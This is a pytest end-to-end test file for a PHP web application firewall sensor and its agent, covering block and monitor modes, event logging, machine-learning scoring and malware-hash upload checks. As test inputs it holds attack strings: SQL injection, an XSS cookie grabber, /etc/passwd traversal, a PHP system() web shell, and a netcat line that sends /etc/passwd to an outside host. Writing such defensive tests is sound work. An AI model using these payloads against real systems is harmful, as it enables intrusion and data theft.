"""End-to-end WAF tests: the PHP sensor in front of the fake web root.

Two ``php -S`` servers run the same docroot with the same sensor:

* port 8080 — ``PILLAR_WAF_MODE=block``: a high-severity hit returns 403.
* port 8081 — ``PILLAR_WAF_MODE=monitor``: the same hit is logged, the request
  is served normally.

The sensor reports hits to the agent, so every test also asserts that the
agent recorded the event. The sensor calls the agent under ``/api/v1`` and
posts events to ``/waf/event``; the ``agent_shim`` container bridges both to
the agent's real endpoints and database.
"""

from __future__ import annotations

import pytest
from mock_hub_server import EICAR_SHA256

SQLI = "1' UNION SELECT username, password FROM users-- -"
XSS = "<script>alert(document.cookie)</script>"
TRAVERSAL = "../../../../etc/passwd"
PHPI = "<?php system($_GET['c']); ?>"

#: A payload no deterministic rule matches: only the supervised model scores it.
#: Proves the sensor's agent round-trip is live, not just its local rules.
ML_ONLY = "cat /etc/passwd | nc 198.51.100.7 4444"

BENIGN = "blue running shoes"

#: The 68-byte EICAR test file. Not malware: it is the industry standard sample,
#: and its SHA-256 is what the canned abuse.ch exports publish.
EICAR_BYTES = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"

CLEAN_UPLOAD = ("report.txt", b"quarterly numbers, nothing executable", "text/plain")


@pytest.fixture()
def intel_knows_eicar(stack):
    """Populate the agent's intel cache from the canned feeds for one test.

    Upload checking reads the cache directly, so unlike the scanner path there
    is no 300 s lookup cache to invalidate and no agent restart is needed.
    """
    proc = stack.pillar("intel", "sync", check=False)
    output = proc.stdout.decode("utf-8", "replace") + proc.stderr.decode("utf-8", "replace")
    assert proc.returncode == 0, output
    yield EICAR_SHA256


@pytest.fixture()
def no_waf_events(stack):
    """Start from an empty WAF event log for the test."""
    stack.clear_waf_events()
    yield
    stack.clear_waf_events()


def _events_for(stack, rule_prefix: str) -> list[dict]:
    return [event for event in stack.waf_events() if event["rule_id"].startswith(rule_prefix)]


class TestBlockMode:
    def test_a_clean_request_is_served(self, php):
        response = php.get("/index.php", params={"q": BENIGN})
        assert response.status_code == 200
        body = response.json()
        assert body["ok"] is True
        assert body["mode"] == "block"

    @pytest.mark.parametrize(
        "payload,rule_id",
        [
            (SQLI, "PILLAR_SQLI"),
            (XSS, "PILLAR_XSS"),
            (PHPI, "PILLAR_PHPI"),
        ],
    )
    def test_an_attack_is_blocked_with_403(self, php, payload, rule_id):
        response = php.get("/index.php", params={"q": payload})
        assert response.status_code == 403, response.text
        assert "Access denied" in response.text
        # The block page must not leak the rule that fired.
        assert rule_id not in response.text

    def test_traversal_is_blocked_on_a_file_parameter(self, php):
        response = php.get("/index.php", params={"file": TRAVERSAL})
        assert response.status_code == 403

    def test_traversal_is_ignored_on_an_unrelated_parameter(self, stack, php_monitor, no_waf_events):
        """The traversal rule is scoped to file-ish parameter names.

        The payload still trips the machine-learning model, so the assertion is
        about which *rule* fired, not about the final verdict.
        """
        response = php_monitor.get("/index.php", params={"q": TRAVERSAL})
        assert response.status_code == 200

        rule_ids = {event["rule_id"] for event in stack.waf_events()}
        assert "PILLAR_TRAVERSAL" not in rule_ids, rule_ids

    def test_traversal_rule_fires_on_a_file_parameter(self, stack, php_monitor, no_waf_events):
        assert php_monitor.get("/index.php", params={"file": TRAVERSAL}).status_code == 200
        rule_ids = {event["rule_id"] for event in stack.waf_events()}
        assert "PILLAR_TRAVERSAL" in rule_ids, rule_ids

    def test_a_php_injection_user_agent_is_blocked(self, php):
        response = php.get("/index.php", headers={"User-Agent": PHPI})
        assert response.status_code == 403

    def test_a_post_body_is_inspected(self, php):
        response = php.post("/index.php", data={"q": SQLI})
        assert response.status_code == 403

    def test_a_cookie_is_inspected(self, stack):
        with stack.php() as client:
            client.cookies.set("session", SQLI)
            response = client.get("/index.php")
        assert response.status_code == 403

    def test_the_agent_records_the_block(self, stack, php, no_waf_events):
        response = php.get("/index.php", params={"q": SQLI})
        assert response.status_code == 403

        events = stack.waf_events()
        rule_ids = {event["rule_id"] for event in events}
        assert "PILLAR_SQLI" in rule_ids, events
        assert "PILLAR_BLOCK" in rule_ids, events

        block = next(event for event in events if event["rule_id"] == "PILLAR_BLOCK")
        assert block["action"] == "block"
        assert block["client_ip"], "the sensor must report the client address"
        assert "union" in (block["detail"] or "").lower()

    def test_a_clean_request_records_no_event(self, stack, php, no_waf_events):
        assert php.get("/index.php", params={"q": BENIGN}).status_code == 200
        assert stack.waf_events() == []


class TestMonitorMode:
    def test_an_attack_is_logged_but_served(self, php_monitor):
        response = php_monitor.get("/index.php", params={"q": SQLI})
        assert response.status_code == 200
        body = response.json()
        assert body["ok"] is True
        assert body["mode"] == "monitor"

    @pytest.mark.parametrize("payload", [SQLI, XSS, PHPI])
    def test_every_attack_family_is_served_in_monitor_mode(self, php_monitor, payload):
        assert php_monitor.get("/index.php", params={"q": payload}).status_code == 200

    def test_the_agent_records_the_hit_without_a_block(self, stack, php_monitor, no_waf_events):
        assert php_monitor.get("/index.php", params={"q": SQLI}).status_code == 200

        events = stack.waf_events()
        rule_ids = {event["rule_id"] for event in events}
        assert "PILLAR_SQLI" in rule_ids, events
        assert "PILLAR_BLOCK" not in rule_ids, "monitor mode must never report a block"

    def test_a_clean_request_records_no_event(self, stack, php_monitor, no_waf_events):
        assert php_monitor.get("/index.php", params={"q": BENIGN}).status_code == 200
        assert stack.waf_events() == []


class TestAgentMlInTheRequestPath:
    """The sensor asks the agent to score requests the rules do not catch."""

    def test_an_ml_only_payload_is_blocked_in_block_mode(self, stack, php, no_waf_events):
        response = php.get("/index.php", params={"q": ML_ONLY})
        assert response.status_code == 403, response.text

        rule_ids = {event["rule_id"] for event in stack.waf_events()}
        assert any(rule_id.startswith("PILLAR_ML_") for rule_id in rule_ids), rule_ids

    def test_an_ml_only_payload_is_logged_in_monitor_mode(self, stack, php_monitor, no_waf_events):
        response = php_monitor.get("/index.php", params={"q": ML_ONLY})
        assert response.status_code == 200

        ml_events = _events_for(stack, "PILLAR_ML_")
        assert ml_events, stack.waf_events()
        # Monitor mode never blocks, so the sensor must not have reported one.
        assert "PILLAR_BLOCK" not in {event["rule_id"] for event in stack.waf_events()}

    def test_the_agent_agrees_with_the_sensor_on_the_same_payload(self, stack, agent):
        """The verdict the sensor acts on is the verdict the API returns."""
        body = agent.post("/waf/inspect", json={"params": {"q": ML_ONLY}}).json()
        assert body["blocked"] is True
        assert body["degraded"] is False
        assert any(signal["kind"] == "supervised" for signal in body["signals"])

    def test_the_sensor_survives_an_unreachable_agent(self, stack):
        """Fail-open: with the agent down the sensor still serves the request."""
        stack.exec_in("agent", "sh", "-c", "kill -STOP 1", check=False)
        try:
            with stack.php(timeout=15.0) as client:
                response = client.get("/index.php", params={"q": BENIGN})
            assert response.status_code == 200
        finally:
            stack.exec_in("agent", "sh", "-c", "kill -CONT 1", check=False)


class TestUploadChecking:
    """The sensor hashes uploaded files and asks the agent about each hash.

    This is the path that used to be inert twice over: the agent served no
    ``/waf/upload-check`` at all, and the sensor posted without a bearer token,
    so even a served endpoint would have rejected it. Both halves are exercised
    here through the real HTTP stack, not a mock.
    """

    def test_a_clean_upload_is_served(self, php):
        response = php.post("/upload", files={"f": CLEAN_UPLOAD})
        assert response.status_code == 200, response.text

    def test_a_known_malware_upload_is_blocked(self, php, intel_knows_eicar):
        response = php.post("/upload", files={"f": ("eicar.txt", EICAR_BYTES, "text/plain")})
        assert response.status_code == 403, response.text

    def test_the_same_upload_is_only_logged_in_monitor_mode(self, php_monitor, intel_knows_eicar):
        response = php_monitor.post(
            "/upload", files={"f": ("eicar.txt", EICAR_BYTES, "text/plain")}
        )
        assert response.status_code == 200, response.text

    def test_the_agent_reports_the_intel_verdict(self, agent, intel_knows_eicar):
        """The sensor's decision comes from this response."""
        body = agent.post("/waf/upload-check", json={"hashes": [EICAR_SHA256]}).json()

        assert body["degraded"] is False
        verdict = body["verdicts"][0]
        assert verdict["verdict"] == "malicious"
        # The source is whatever feed the hub attributes the hash to, and it must
        # be a real name rather than the label "hub": provenance is preserved so
        # the per-source numbers on the Threat intel page stay truthful. The mock
        # hub publishes it under "mock"; production hubs name the upstream feed.
        assert verdict["source"], verdict
        assert verdict["source"] != "hub", "provenance must not be relabelled 'hub'"

    def test_an_unknown_hash_is_not_malicious(self, agent):
        body = agent.post("/waf/upload-check", json={"hashes": ["0" * 64]}).json()

        assert body["verdicts"][0]["verdict"] == "unknown"
        assert body["verdicts"][0]["source"] is None

    def test_the_endpoint_rejects_an_unauthenticated_caller(self, anon_agent):
        response = anon_agent.post("/waf/upload-check", json={"hashes": [EICAR_SHA256]})
        assert response.status_code == 401

